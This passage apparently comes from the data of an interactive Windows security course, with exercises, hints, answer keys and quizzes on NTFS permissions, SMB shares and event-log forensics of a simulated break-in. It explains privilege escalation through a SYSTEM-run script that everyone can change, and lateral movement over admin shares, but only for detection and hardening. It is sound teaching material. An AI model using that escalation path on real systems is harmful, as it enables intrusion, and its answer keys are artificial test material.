<code>(OI)(CI)</code> makes the right go on to everything below. In PowerShell, the entry must be in quotes.",answer:{cmds:['[psadmin] icacls C:\\Data\\Payroll /grant "Payroll:(OI)(CI)M"','[psadmin] icacls C:\\Data\\Payroll /remove Users "Authenticated Users"']},titleHtml:"Let the group <code>Payroll</code> change files there, and take the rights of <code>Users</code> and <code>Authenticated Users</code> away"},{id:"test",title:"Test it: try to read `bonus.txt` again in the normal window",type:"simulated_state",condition:"pserror ~ /Unauthorized/ && noace(C:\\Data\\Payroll, Users)",see:{t:"Give and take",id:"s-give-and-take"},near:[{k:"if",cond:"read(/C/Data/Payroll/bonus.txt) && ace(C:\\Data\\Payroll, Users)",html:"Users still have a right there. Look with <code>icacls C:\\Data\\Payroll</code>."}],hints:["The same command as at the beginning, in the normal window.","<code>Get-Content C:\\Data\\Payroll\\bonus.txt</code>"],learnHtml:"Never trust a setting that you have not tested. Mary is not in the group, so now she must get an error.",answer:{cmds:["[powershell] Get-Content C:\\Data\\Payroll\\bonus.txt"]},titleHtml:"Test it: try to read <code>bonus.txt</code> again in the normal window"},{id:"deny",title:"Owen is in the group `Planning` like Lily, but cannot open `C:\\Data\\Plans\\new-berth.txt`. Which kind of entry stops him?",type:"answer_submitted",prompt:"One word",accept:["deny","a deny entry","(deny)"],see:{t:"Who wins?",id:"s-who-wins"},near:[{k:"ans",v:"read",html:"That is the right. But the entry does not give it. Which word stands in front?"},{k:"cmd",re:"icacls c:\\\\data\\\\plans\\s*$",fl:"i",html:"That is the folder. The special entry is on the file: <code>icacls C:\\Data\\Plans\\new-berth.txt</code>."}],hints:["Look at the file: <code>icacls C:\\Data\\Plans\\new-berth.txt</code>, in the administrator window.","The line with owen has a mark that the others do not have.","It is a <strong>Deny</strong> entry. It wins against every Allow. Perhaps somebody was angry once, and forgot about it."],learnHtml:"Lily and Owen are in the same group, and the group may change files. Still, Owen gets &quot;Access is denied&quot;. So there must be an entry that is only for him.",answer:{v:"deny"},titleHtml:"Owen is in the group <code>Planning</code> like Lily, but cannot open <code>C:\\Data\\Plans\\new-berth.txt</code>. Which kind of entry stops him?"},{id:"own",title:"Nobody can open `C:\\Data\\Archive`, not even you. Become its owner, then give yourself the right to read",detail:"Do it with everything inside: `/r` and `/t`.",type:"simulated_state",condition:"read(/C/Data/Archive/contracts-2019.txt)",see:{t:"The owner",id:"s-the-owner"},near:[{k:"if",cond:"ntowner(C:\\Data\\Archive, Administrators) || ntowner(C:\\Data\\Archive, mary)",html:"You own it. Now give yourself the right: <code>icacls C:\\Data\\Archive /grant &quot;mary:(OI)(CI)F&quot; /t</code>."},{k:"cmd",re:"^takeown.*archive\\s*$",fl:"i",html:"That is only the folder. Add <code>/r /d y</code> for everything inside."}],hints:["<code>takeown /f</code> with the path, <code>/r</code> for everything inside.","Then <code>icacls</code> with <code>/grant &quot;mary:(OI)(CI)F&quot;</code> and <code>/t</code>.","<code>takeown /f C:\\Data\\Archive /r /d y</code>, <code>icacls C:\\Data\\Archive /grant &quot;mary:(OI)(CI)F&quot; /t</code>, then <code>Get-Content C:\\Data\\Archive\\contracts-2019.txt</code>"],learnHtml:"This folder belonged to Martin, who has left. Only he had rights. But an administrator can take over the <strong>ownership</strong>, and an owner may change the rights. So it needs three steps: own, allow, read.",answer:{cmds:["[psadmin] takeown /f C:\\Data\\Archive /r /d y",'[psadmin] icacls C:\\Data\\Archive /grant "mary:(OI)(CI)F" /t',"[psadmin] Get-Content C:\\Data\\Archive\\contracts-2019.txt"]},titleHtml:"Nobody can open <code>C:\\Data\\Archive</code>, not even you. Become its owner, then give yourself the right to read",detailHtml:"Do it with everything inside: <code>/r</code> and <code>/t</code>."},{id:"hidden",title:"List the shares. What is the hidden share for the whole drive C: called?",type:"answer_submitted",prompt:"Share",accept:["c$"],see:{t:"Shares",id:"s-shares"},near:[{k:"ans",v:"admin$",html:"That one leads to C:\\Windows. Which one is the whole drive?"},{k:"ans",v:"scans",html:"That one was made by a person. Look for the path <code>C:\\</code>."}],hints:["<code>Get-SmbShare</code> shows all of them, also the hidden ones.","Look at the column Path. Which one belongs to <code>C:\\</code>?","It is <strong>C$</strong>. Administrators can open the whole drive over the network with it."],learnHtml:"A <strong>share</strong> makes a folder visible on the network. Some exist on every Windows without anybody asking for them. Names with a dollar sign at the end do not appear in lists.",answer:{v:"c$"},titleHtml:"List the shares. What is the hidden share for the whole drive C: called?"},{id:"eff",title:"The share `Scans` gives `Everyone` full rights. The folder gives `Users` read. What can Owen really do over the network?",type:"answer_submitted",prompt:"One word",accept:["read","only read","read only","lesen"],see:{t:"Shares",id:"s-shares"},near:[{k:"ans",v:"full",html:"Only if both doors allowed it. What does the folder say?"},{k:"ans",v:"nothing",html:"Both allow reading. So that is possible."},{k:"ans",v:"change",html:"The folder does not allow it. The stricter one decides."}],hints:["The share allows everything. What does the folder allow?","The stricter one decides.","Owen can only <strong>read</strong>. The careless share does no harm here, because the folder is strict."],learnHtml:"Over the network, a request has to pass two doors: the rights of the share, and the rights of the folder. It gets only what <strong>both</strong> allow.",answer:{v:"read"},titleHtml:"The share <code>Scans</code> gives <code>Everyone</code> full rights. The folder gives <code>Users</code> read. What can Owen really do over the network?"},{id:"share",title:"Share `C:\\Data\\Timetables` as `Timetables`, so that `Users` can read it",type:"simulated_state",condition:"shareacc(Timetables, Users, Read) && noshareacc(Timetables, Everyone)",see:{t:"Shares",id:"s-shares"},near:[{k:"if",cond:"share(Timetables) && shareacc(Timetables, Everyone, Read)",html:"Without a name, Everyone gets the right to read. Remove it, and make it again with <code>-ReadAccess Users</code>: <code>Remove-SmbShare Timetables -Force</code>."},{k:"cmd",re:"fullaccess|changeaccess",fl:"i",html:"They only have to read. Use <code>-ReadAccess Users</code>."}],hints:["<code>New-SmbShare</code> gets the name, the path, and who may read.","<code>New-SmbShare Timetables C:\\Data\\Timetables -ReadAccess Users</code>"],learnHtml:"Everybody should be able to read the timetables over the network, but not change them. Give exactly this right, to exactly these people.",answer:{cmds:["[psadmin] New-SmbShare Timetables C:\\Data\\Timetables -ReadAccess Users"]},titleHtml:"Share <code>C:\\Data\\Timetables</code> as <code>Timetables</code>, so that <code>Users</code> can read it"},{id:"hole",title:"Two scripts in `C:\\Tools` run every night as SYSTEM. Everyone may change one of them. Which one?",type:"answer_submitted",prompt:"File",accept:["backup.cmd","C:\\Tools\\backup.cmd"],see:{t:"The dangerous combination",id:"s-the-dangerous-combination"},near:[{k:"ans",v:"cleanup.cmd",html:"There, users may only read. Look at the other one: <code>icacls C:\\Tools\\backup.cmd</code>."},{k:"cmd",re:"^icacls c:\\\\tools\\s*$",fl:"i",html:"That is the folder, and it is fine. Look at the files: <code>icacls C:\\Tools\\*.cmd</code>."}],hints:["Look at each file with <code>icacls C:\\Tools\\*.cmd</code>.","Who should be able to change them? Only administrators and the system. Look for <code>Everyone</code>.","<code>Everyone:(M)</code> stands at <strong>backup.cmd</strong>."],learnHtml:"The scripts in <code>C:\\Tools</code> run every night as <strong>SYSTEM</strong>. If a normal user can change one of them, that user decides what SYSTEM does tonight. Testers and attackers look for exactly this.",answer:{v:"backup.cmd"},titleHtml:"Two scripts in <code>C:\\Tools</code> run every night as SYSTEM. Everyone may change one of them. Which one?"},{id:"close",title:"Close this hole",type:"simulated_state",condition:"noace(C:\\Tools\\backup.cmd, Everyone) && can(C:\\Tools\\backup.cmd, SYSTEM, RX)",see:{t:"The dangerous combination",id:"s-the-dangerous-combination"},near:[{k:"cmd",re:"\\/deny .*everyone",fl:"i",html:"Deny also hits SYSTEM and yourself, because everyone means everyone. Remove the entry instead: <code>/remove Everyone</code>."}],hints:["<code>icacls</code> with <code>/remove</code>.","<code>icacls C:\\Tools\\backup.cmd /remove Everyone</code>"],learnHtml:"Remove the entry of Everyone. The system and the administrators keep theirs, so the backup still works tonight. Then read the script once more. Is it still the original?",answer:{cmds:["[psadmin] icacls C:\\Tools\\backup.cmd /remove Everyone"]},titleHtml:"Close this hole"}],flags:[],quiz:[{id:"q1",prompt:"A person has Allow from one group and Deny from another. What wins?",options:["Allow","Windows asks","Deny","The older one"],correct:2,explanation:"Deny entries are checked first. Use them rarely, because they are easily forgotten. It is better not to allow in the first place.",promptHtml:"A person has Allow from one group and Deny from another. What wins?",optionsHtml:["Allow","Windows asks","Deny","The older one"],explHtml:"Deny entries are checked first. Use them rarely, because they are easily forgotten. It is better not to allow in the first place."},{id:"q2",prompt:"The share says Change, the folder says Read. What can people do over the network?",options:["Nothing","Change","Full control","Read"],correct:3,explanation:"Both are checked, and the stricter one decides. On the computer itself, only the NTFS permissions count.",promptHtml:"The share says Change, the folder says Read. What can people do over the network?",optionsHtml:["Nothing","Change","Full control","Read"],explHtml:"Both are checked, and the stricter one decides. On the computer itself, only the NTFS permissions count."},{id:"q3",prompt:"Why is it dangerous when everyone can change a script that SYSTEM runs?",options:["Anybody can write commands into it, and they run with full rights","The script gets slower","It cannot be deleted","It is not dangerous"],correct:0,explanation:"One line in the script, and one night later the attacker is SYSTEM. Such files are among the first things a tester looks for.",promptHtml:"Why is it dangerous when everyone can change a script that SYSTEM runs?",optionsHtml:["Anybody can write commands into it, and they run with full rights","The script gets slower","It cannot be deleted","It is not dangerous"],explHtml:"One line in the script, and one night later the attacker is SYSTEM. Such files are among the first things a tester looks for."},{id:"q4",prompt:"What does `(OI)(CI)` mean in an entry?",options:["Files and folders below get the same right","Only for the owner","It is forbidden","It is only for programs"],correct:0,explanation:"Object Inherit and Container Inherit. Without them, the right holds only for this one folder.",promptHtml:"What does <code>(OI)(CI)</code> mean in an entry?",optionsHtml:["Files and folders below get the same right","Only for the owner","It is forbidden","It is only for programs"],explHtml:"Object Inherit and Container Inherit. Without them, the right holds only for this one folder."},{id:"q5",prompt:"What does the `$` at the end of a share name do?",options:["It is read-only","The share does not appear in lists on the network","It is encrypted","It costs money"],correct:1,explanation:"Hidden is not protected. Whoever knows the name and is an administrator can open `C$`.",promptHtml:"What does the <code>$</code> at the end of a share name do?",optionsHtml:["It is read-only","The share does not appear in lists on the network","It is encrypted","It costs money"],explHtml:"Hidden is not protected. Whoever knows the name and is an administrator can open <code>C$</code>."}],groups:[{title:"Too open",checks:["read","who","inh"]},{title:"Close it",checks:["grp","cut","give","test"]},{title:"Riddles",checks:["deny","own"]},{title:"On the network",checks:["hidden","eff","share"]},{title:"The hole",checks:["hole","close"]}],walk:`<ol>
<li>Normal window: <code>Get-Content C:\\Data\\Payroll\\bonus.txt</code></li>
<li><code>icacls C:\\Data\\Payroll</code>: Users have RX</li>
<li><code>(I)</code> means inherited</li>
<li>Administrator: <code>New-LocalGroup Payroll</code>, <code>Add-LocalGroupMember Payroll paige</code></li>
<li><code>icacls C:\\Data\\Payroll /inheritance:d</code></li>
<li><code>icacls C:\\Data\\Payroll /grant &quot;Payroll:(OI)(CI)M&quot;</code>, <code>icacls C:\\Data\\Payroll /remove Users &quot;Authenticated Users&quot;</code></li>
<li>Normal window: <code>Get-Content C:\\Data\\Payroll\\bonus.txt</code> is denied</li>
<li><code>icacls C:\\Data\\Plans\\new-berth.txt</code>: owen has DENY</li>
<li><code>takeown /f C:\\Data\\Archive /r /d y</code>, <code>icacls C:\\Data\\Archive /grant &quot;mary:(OI)(CI)F&quot; /t</code>, <code>Get-Content C:\\Data\\Archive\\contracts-2019.txt</code></li>
<li><code>Get-SmbShare</code>: C$</li>
<li>The stricter one counts: Read</li>
<li><code>New-SmbShare Timetables C:\\Data\\Timetables -ReadAccess Users</code></li>
<li><code>Get-ChildItem C:\\Tools | Get-Acl | Format-List Path, AccessToString</code>: backup.cmd</li>
<li><code>icacls C:\\Tools\\backup.cmd /remove Everyone</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to read an access control list</li>
<li>How inheritance works, and how to interrupt it</li>
<li>How to give and take rights</li>
<li>How shares and permissions work together</li>
</ul>
<h2 id="s-the-access-control-list">The access control list</h2>
<p>Linux has three sets of rights: owner, group, others. NTFS has a list, as long as you like. Each file and folder has an <strong>ACL</strong>, an access control list, and each line in it is an <strong>ACE</strong>, an entry: who, allowed or denied, what.</p>
<pre><code>PS C:\\&gt; icacls C:\\Data\\Payroll
C:\\Data\\Payroll BUILTIN\\Administrators:(I)(OI)(CI)(F)
                NT AUTHORITY\\SYSTEM:(I)(OI)(CI)(F)
                BUILTIN\\Users:(I)(OI)(CI)(RX)
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Right</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>F</code></td>
<td>Full control: everything, also changing the rights</td>
</tr>
<tr>
<td><code>M</code></td>
<td>Modify: read, write, delete</td>
</tr>
<tr>
<td><code>RX</code></td>
<td>Read and run</td>
</tr>
<tr>
<td><code>R</code></td>
<td>Read</td>
</tr>
<tr>
<td><code>W</code></td>
<td>Write</td>
</tr>
</tbody></table></div>
<div class="md-t"><table>
<thead>
<tr>
<th>Mark</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>(I)</code></td>
<td><strong>Inherited</strong> from the folder above</td>
</tr>
<tr>
<td><code>(OI)</code></td>
<td>Object Inherit: files in here get it, too</td>
</tr>
<tr>
<td><code>(CI)</code></td>
<td>Container Inherit: folders in here get it, too</td>
</tr>
<tr>
<td><code>(IO)</code></td>
<td>Inherit Only: not for this folder itself</td>
</tr>
<tr>
<td><code>(DENY)</code></td>
<td>Forbids instead of allowing</td>
</tr>
</tbody></table></div>
<p><code>Get-Acl C:\\Data\\Payroll | Format-List</code> shows the same with whole words, and the owner. In the file window it is under Properties.</p>
<p><strong>A new folder at the top of C: is open.</strong> By default, every user can read it, and signed-in users can even change files in it. Many companies have found their secrets there.</p>
<h2 id="s-who-wins">Who wins?</h2>
<ol>
<li>A direct <strong>Deny</strong></li>
<li>A direct Allow</li>
<li>An inherited Deny</li>
<li>An inherited Allow</li>
</ol>
<p>What nobody allows is forbidden. If a person is in several groups, the rights are added up, but a Deny takes away. Use Deny only when there is no other way.</p>
<h2 id="s-inheritance">Inheritance</h2>
<p>Rights flow from a folder to everything in it. That is comfortable, until one folder has to be different. Then you cut it off:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>icacls path /inheritance:d</code></td>
<td>Cuts, and copies the current entries</td>
</tr>
<tr>
<td><code>icacls path /inheritance:r</code></td>
<td>Cuts, and removes the inherited entries. Careful: you can lock yourself out</td>
</tr>
<tr>
<td><code>icacls path /inheritance:e</code></td>
<td>Connects again</td>
</tr>
<tr>
<td><code>icacls path /reset</code></td>
<td>Back to only inherited rights</td>
</tr>
</tbody></table></div>
<h2 id="s-give-and-take">Give and take</h2>
<pre><code>icacls C:\\Data\\Payroll /grant &quot;Payroll:(OI)(CI)M&quot;
icacls C:\\Data\\Payroll /remove Users
icacls C:\\Data\\Payroll /deny &quot;owen:R&quot;
</code></pre>
<p>In PowerShell, put the entry in <strong>quotes</strong>. Otherwise PowerShell tries to run what is in the brackets.</p>
<p><code>/t</code> does it for everything inside. <code>/grant:r</code> replaces old entries of the same person instead of adding to them.</p>
<p><strong>Rights for groups, not for people.</strong> When somebody changes the department, you change one group, not five hundred folders.</p>
<h2 id="s-the-owner">The owner</h2>
<p>Every file has an <strong>owner</strong>. The owner may always change the permissions, even with no other right. An administrator can take over the ownership. That is the way into a folder that nobody can open any more:</p>
<pre><code>takeown /f C:\\Data\\Archive /r /d y
icacls C:\\Data\\Archive /grant &quot;mary:(OI)(CI)F&quot; /t
</code></pre>
<p>First owner, then rights, then open. It leaves traces, and that is good.</p>
<h2 id="s-shares">Shares</h2>
<p>A <strong>share</strong> makes a folder available on the network, as <code>\\\\WS-12\\Timetables</code>. The protocol is <strong>SMB</strong>, on port 445.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>Get-SmbShare</code></td>
<td>Lists the shares</td>
</tr>
<tr>
<td><code>New-SmbShare Timetables C:\\Data\\Timetables -ReadAccess Users</code></td>
<td>Makes one</td>
</tr>
<tr>
<td><code>Get-SmbShareAccess Scans</code></td>
<td>Who may use it?</td>
</tr>
<tr>
<td><code>Remove-SmbShare Scans</code></td>
<td>Ends it. The files stay</td>
</tr>
</tbody></table></div>
<p>A share has its own, simpler rights: Read, Change, Full. Over the network, <strong>both</strong> are checked, and the stricter one counts:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Share</th>
<th>Folder</th>
<th>Over the network</th>
<th>At the computer</th>
</tr>
</thead>
<tbody><tr>
<td>Full</td>
<td>Read</td>
<td>Read</td>
<td>Read</td>
</tr>
<tr>
<td>Read</td>
<td>Modify</td>
<td>Read</td>
<td>Modify</td>
</tr>
<tr>
<td>Change</td>
<td>nothing</td>
<td>nothing</td>
<td>nothing</td>
</tr>
</tbody></table></div>
<p>Names with a <code>$</code> at the end are hidden. <code>C$</code> and <code>ADMIN$</code> exist on every Windows, for administrators. Attackers with stolen administrator accounts use them to move from computer to computer.</p>
<h2 id="s-the-dangerous-combination">The dangerous combination</h2>
<p>Look for files that <strong>a strong account runs and a weak account can change</strong>: scripts of scheduled tasks, programs of services, folders in the search path. One added line is enough. This is one of the most common ways to get more rights on a Windows computer.</p>
<pre><code>Get-ChildItem C:\\Tools | Get-Acl | Format-List Path, AccessToString
</code></pre>
<p>Everyone, Users or Authenticated Users with <code>M</code>, <code>W</code> or <code>F</code> is the alarm.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/icacls" target="_blank" rel="noopener noreferrer">icacls</a></li>
<li><a href="https://learn.microsoft.com/en-us/windows/win32/secauthz/access-control-lists" target="_blank" rel="noopener noreferrer">Access control lists</a></li>
<li><a href="https://cwe.mitre.org/data/definitions/732.html" target="_blank" rel="noopener noreferrer">CWE-732: Incorrect Permission Assignment</a></li>
</ul>
`,module:"04-windows-101",rabbits:[{id:"panama",title:"Eleven million open files",story:"In 2016, somebody gave 11.5 million documents of a law firm in Panama to journalists: 2.6 terabytes. The website of the firm had not been updated for months, and it stood on the same network as the mail. A prime minister resigned within days.",clue:"Share a folder with the name of the country where it happened.",when:"tried(/panama/i)",link:["The Panama Papers","https://en.wikipedia.org/wiki/Panama_Papers"],clueHtml:"Share a folder with the name of the country where it happened."},{id:"everyonefull",title:"Just give Everyone full control",story:"It is the oldest advice in every forum: it does not work, so give Everyone full control. It works at once, and it stays like that for ten years. Then the auditor comes, or somebody worse.",clue:"Follow the worst advice from the forums: give `Everyone` everything on some folder.",when:`tried(/\\/grant(:r)? ['\\"]?everyone:(\\([oci]+\\))*\\(?f/i)`,link:["The principle of least privilege","https://en.wikipedia.org/wiki/Principle_of_least_privilege"],clueHtml:"Follow the worst advice from the forums: give <code>Everyone</code> everything on some folder."},{id:"ntldr",title:"The file system from a divorce",story:"NTFS was born in 1993. Microsoft and IBM had been building a system called OS/2 together, then they separated. Each kept a version of the file system. For years, both used the same number on the disk: 07.",clue:"Ask PowerShell which file system drive C: uses. You want only that word.",when:"typed(/\\(\\s*get-volume.*\\)\\.filesystem|get-volume.*(select|expandproperty|format).*filesystem/i)",link:["NTFS","https://en.wikipedia.org/wiki/NTFS"],clueHtml:"Ask PowerShell which file system drive C: uses. You want only that word."}]},{schema_version:1,id:"09-event-logs",title:"Event logs, the black box",summary:"Somebody was busy on this laptop last night. Windows wrote it all down. Learn to ask for the right lines, and switch on the recording that is missing.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["windows","event logs","forensics","auditing","powershell"],objectives:["Search the event logs quickly","Read failed and successful sign-ins","Follow an attack through the Security log","Switch on useful auditing"],standards:{mitre_attack:["T1110.001","T1078.003","T1136.001","T1070.001","T1059.001"],nist:["SP 800-92"]},lesson:"lesson.md",desktop:{machine:"win",term:"psadmin",apps:["psadmin","powershell","eventvwr","guide"],open:["powershell"],policy:{audit:{"Process Creation":"No Auditing"}},users:{helpdesk2:{full:"",pw:"x",set:"7h",last:"6h"}},groups:{Administrators:{members:["helpdesk2"]}},events:[{id:1102,prov:"Microsoft-Windows-Eventlog",at:"2026-11-16T08:20:11",lvl:4,data:{SubjectUserName:"martin",SubjectDomainName:"WS-12"}},{id:4625,at:"2026-11-17T10:12:03",data:{TargetUserName:"mary",LogonType:2,FailureReason:"Unknown user name or bad password.",Status:"0xC000006D",IpAddress:"127.0.0.1",WorkstationName:"WS-12"}},{id:4625,at:"2026-11-18T02:14:07",repeat:22,step:41,data:{TargetUserName:"paige",LogonType:3,FailureReason:"Unknown user name or bad password.",Status:"0xC000006D",IpAddress:"10.20.4.66",WorkstationName:"KIOSK-2"}},{id:4624,at:"2026-11-18T02:31:48",data:{TargetUserName:"paige",LogonType:3,IpAddress:"10.20.4.66",WorkstationName:"KIOSK-2"}},{id:4672,at:"2026-11-18T02:31:48",data:{SubjectUserName:"paige"}},{id:4720,at:"2026-11-18T02:36:20",data:{SubjectUserName:"paige",SubjectDomainName:"WS-12",TargetUserName:"helpdesk2"}},{id:4732,at:"2026-11-18T02:36:41",data:{SubjectUserName:"paige",SubjectDomainName:"WS-12",MemberName:"WS-12\\helpdesk2",TargetUserName:"Administrators"}},{id:4624,at:"2026-11-18T02:44:10",data:{TargetUserName:"helpdesk2",LogonType:10,IpAddress:"10.20.4.66",WorkstationName:"KIOSK-2"}}]},checks:[{id:"list",title:"Which event logs are there? List them",type:"simulated_state",condition:"typed(/get-winevent .*-listlog/i) || typed(/^wevtutil (el|enum-logs)/i)",see:{t:"The logs",id:"s-the-logs"},near:[{k:"prog",name:"get-winevent"}],hints:["<code>Get-WinEvent</code> has a parameter that lists the logs instead of the events.","Type <code>Get-WinEvent -ListLog *</code>."],learnHtml:"Windows keeps many logs. You will need only a few of them, but it is good to know that the others exist. <code>Get-WinEvent</code> is the command for all of them.",answer:{cmds:["Get-WinEvent -ListLog *"]},titleHtml:"Which event logs are there? List them"},{id:"new",title:"Show the 10 newest events of the `System` log",type:"simulated_state",condition:"typed(/get-winevent(?=.*system)(?=.*-max\\w* 10\\b)/i) || typed(/get-eventlog(?=.*system)(?=.*-newest 10\\b)/i)",see:{t:"Search with PowerShell",id:"s-search-with-powershell"},near:[{k:"cmd",re:"^get-winevent (-logname )?system\\s*$",fl:"i",html:"That is the whole log. Add <code>-MaxEvents 10</code>."}],hints:["Say which log with <code>-LogName</code>, and how many with <code>-MaxEvents</code>.","<code>Get-WinEvent -LogName System -MaxEvents 10</code>"],learnHtml:"A log can hold a million events, so always say how many you want. The newest come first. The <strong>System</strong> log tells you about services, drivers and restarts.",answer:{cmds:["Get-WinEvent -LogName System -MaxEvents 10"]},titleHtml:"Show the 10 newest events of the <code>System</code> log"},{id:"deny",title:"Now try the `Security` log, in the normal window",type:"simulated_state",condition:"pserror ~ /Unauthorized|SecurityException/",see:{t:"The logs",id:"s-the-logs"},near:[],hints:["The same command as before, with another name of the log, in the normal window.","<code>Get-WinEvent -LogName Security -MaxEvents 10</code>"],learnHtml:"The <strong>Security</strong> log holds who signed in, when and from where. That is nobody&#39;s business but the administrator&#39;s. So the normal window is refused.",answer:{cmds:["[powershell] Get-WinEvent -LogName Security -MaxEvents 10"]},titleHtml:"Now try the <code>Security</code> log, in the normal window"},{id:"count",title:"Event **4625** is a failed sign-in. How many are there?",detail:"From here on, use the administrator window.",type:"answer_submitted",prompt:"Number",accept:["23"],see:{t:"Numbers to know",id:"s-numbers-to-know"},near:[{k:"cmd",re:"filterhashtable @\\{.*,.*id",fl:"i",html:"Between the parts there is a semicolon, not a comma: <code>@{LogName=&#39;Security&#39;; Id=4625}</code>."},{k:"cmd",re:"filterhashtable \\(",fl:"i",html:"The filter needs curly brackets with an @ in front: <code>@{LogName=&#39;Security&#39;; Id=4625}</code>."},{k:"ans",v:"22",html:"Those are the ones from last night. One more happened before, when Mary mistyped."}],hints:["The filter has two parts: <code>LogName=&#39;Security&#39;</code> and <code>Id=4625</code>, with a semicolon between them.","<code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4625}</code> lists them. Put brackets around it and add <code>.Count</code>.","There are <strong>23</strong>."],learnHtml:"Everything has a number. <strong>4625</strong> means: a sign-in failed. One or two are normal, because people mistype. Twenty at night are not. The filter in <code>@{...}</code> asks the log for exactly this number.",answer:{v:"23"},titleHtml:"Event <strong>4625</strong> is a failed sign-in. How many are there?",detailHtml:"From here on, use the administrator window."},{id:"ip",title:"Nearly all of them come from one address. Which one?",type:"answer_submitted",prompt:"IP address",accept:["10.20.4.66"],see:{t:"Search with PowerShell",id:"s-search-with-powershell"},near:[{k:"ans",v:"127.0.0.1",html:"That was Mary herself, at the keyboard. Look at the newest event."},{k:"ans",v:"kiosk-2",html:"That is the name of the computer. Its address stands next to it."}],hints:["Take the newest one and look at it in full: <code>-MaxEvents 1 | Format-List</code>.","Look for Source Network Address at the end of the message.","It is <strong>10.20.4.66</strong>, the computer KIOSK-2. The one in the lobby?"],learnHtml:"The table shows only the first line of each event. <code>Format-List</code> shows all of it: which account, from which address, and why it failed.",answer:{v:"10.20.4.66"},titleHtml:"Nearly all of them come from one address. Which one?"},{id:"type",title:"What is the **Logon Type** of these attempts?",type:"answer_submitted",prompt:"Number",accept:["3","3 (network)","network"],see:{t:"Logon types",id:"s-logon-types"},near:[{k:"ans",v:"2",html:"That was Mary at her keyboard. Look at the ones from the night."},{k:"ans",v:"10",html:"That one comes later, with event 4624. Look at the failed ones."}],hints:["It stands in the same event, under Logon Information.","<code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4625} -MaxEvents 1 | Format-List</code>","It is type <strong>3</strong>: over the network, for example through a shared folder."],learnHtml:"The <strong>logon type</strong> says how somebody tried to come in: at the keyboard, over the network, with Remote Desktop. It is one of the first things to look at.",answer:{v:"3"},titleHtml:"What is the <strong>Logon Type</strong> of these attempts?"},{id:"gui",title:"Open the **Event Viewer** and filter the Security log for event 4625",type:"simulated_state",condition:"ev-filter ~ /^Security:.*4625/",see:{t:"Search with PowerShell",id:"s-search-with-powershell"},near:[{k:"if",cond:"ev-log == Security",html:"Now Action &gt; Filter Current Log... Write 4625 into the field Event IDs."}],hints:["Open the Event Viewer, and choose Security under Windows Logs on the left.","Open <strong>Action &gt; Filter Current Log...</strong> in the menu, or the same entry in the pane Actions on the right. Write 4625 into Event IDs, and press OK."],learnHtml:"The <strong>Event Viewer</strong> does the same with the mouse. It is slower for counting, but good for reading. Its filter understands the same numbers.",answer:{steps:["Open <strong>Action &gt; Filter Current Log...</strong> in the menu, or the same entry in the pane Actions on the right.","Write 4625 into Event IDs, and press OK."]},titleHtml:"Open the <strong>Event Viewer</strong> and filter the Security log for event 4625"},{id:"in",title:"Did they get in? At what time did a sign-in from this address succeed for the first time?",detail:"Event 4624, last night.",type:"answer_submitted",prompt:"HH:MM",accept:["02:31","2:31","2:31 am","02:31:48","2:31:48","2:31:48 am"],see:{t:"Two patterns of guessing",id:"s-two-patterns-of-guessing"},near:[{k:"ans",v:"02:44",html:"That is the second success, with another account. The first one is at the bottom of the list."},{k:"ans",v:"02:14",html:"That is when the guessing began. When did it succeed? Event 4624."}],hints:["Use the same filter with <code>Id=4624</code>, and add <code>; IpAddress=&#39;10.20.4.66&#39;</code>.","<code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4624; IpAddress=&#39;10.20.4.66&#39;}</code>. The oldest one is at the bottom.","At <strong>02:31</strong> the password of Paige was right. From this moment on, somebody else was working with her account."],learnHtml:"Twenty-two wrong passwords in fifteen minutes: somebody was guessing. The important question is what came next. <strong>4624</strong> is a successful sign-in. The address can be a part of the filter.",answer:{v:"02:31"},titleHtml:"Did they get in? At what time did a sign-in from this address succeed for the first time?",detailHtml:"Event 4624, last night."},{id:"acc",title:"Five minutes later, a new account was created. What is it called?",detail:"Event 4720.",type:"answer_submitted",prompt:"Name",accept:["helpdesk2"],see:{t:"Numbers to know",id:"s-numbers-to-know"},near:[{k:"ans",v:"paige",html:"Her account was used to do it. Look at New Account in the event."}],hints:["The same filter, with <code>Id=4720</code>. Add <code>| Format-List</code>.","<code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=4720} | Format-List</code>","The new account is <strong>helpdesk2</strong>. The name sounds harmless on purpose."],learnHtml:"Attackers like to have a second way in, in case the first one is closed. Event <strong>4720</strong> means: an account was created.",answer:{v:"helpdesk2"},titleHtml:"Five minutes later, a new account was created. What is it called?",detailHtml:"Event 4720."},{id:"grp",title:"Into which group was it put?",type:"answer_submitted",prompt:"Group",accept:["administrators","builtin\\administrators"],see:{t:"Numbers to know",id:"s-numbers-to-know"},near:[{k:"ans",v:"users",html:"Ordinary users are no use to an attacker. Look at event 4732."}],hints:["The same filter, with <code>Id=4732</code>.","Look for Group Name at the end of the event.","It is the group <strong>Administrators</strong>."],learnHtml:"Event <strong>4732</strong> says that somebody was put into a group. Together with 4720 it tells the whole story: create an account, and give it power.",answer:{v:"administrators"},titleHtml:"Into which group was it put?"},{id:"clr",title:"Somebody emptied the Security log on 16 November. Who?",detail:"Even that leaves an event: 1102.",type:"answer_submitted",prompt:"Account",accept:["martin","ws-12\\martin"],see:{t:"The log itself",id:"s-the-log-itself"},near:[{k:"ans",v:"mary",html:"Look at Account Name in event 1102."}],hints:["The number is 1102.","<code>Get-WinEvent -FilterHashtable @{LogName=&#39;Security&#39;; Id=1102} | Format-List</code>","It was <strong>martin</strong>. He left the company a year ago. So who used his account? Another question for the report."],learnHtml:"Who clears the Security log usually has something to hide. Windows writes the name of the person into the new, empty log. This event cannot be avoided.",answer:{v:"martin"},titleHtml:"Somebody emptied the Security log on 16 November. 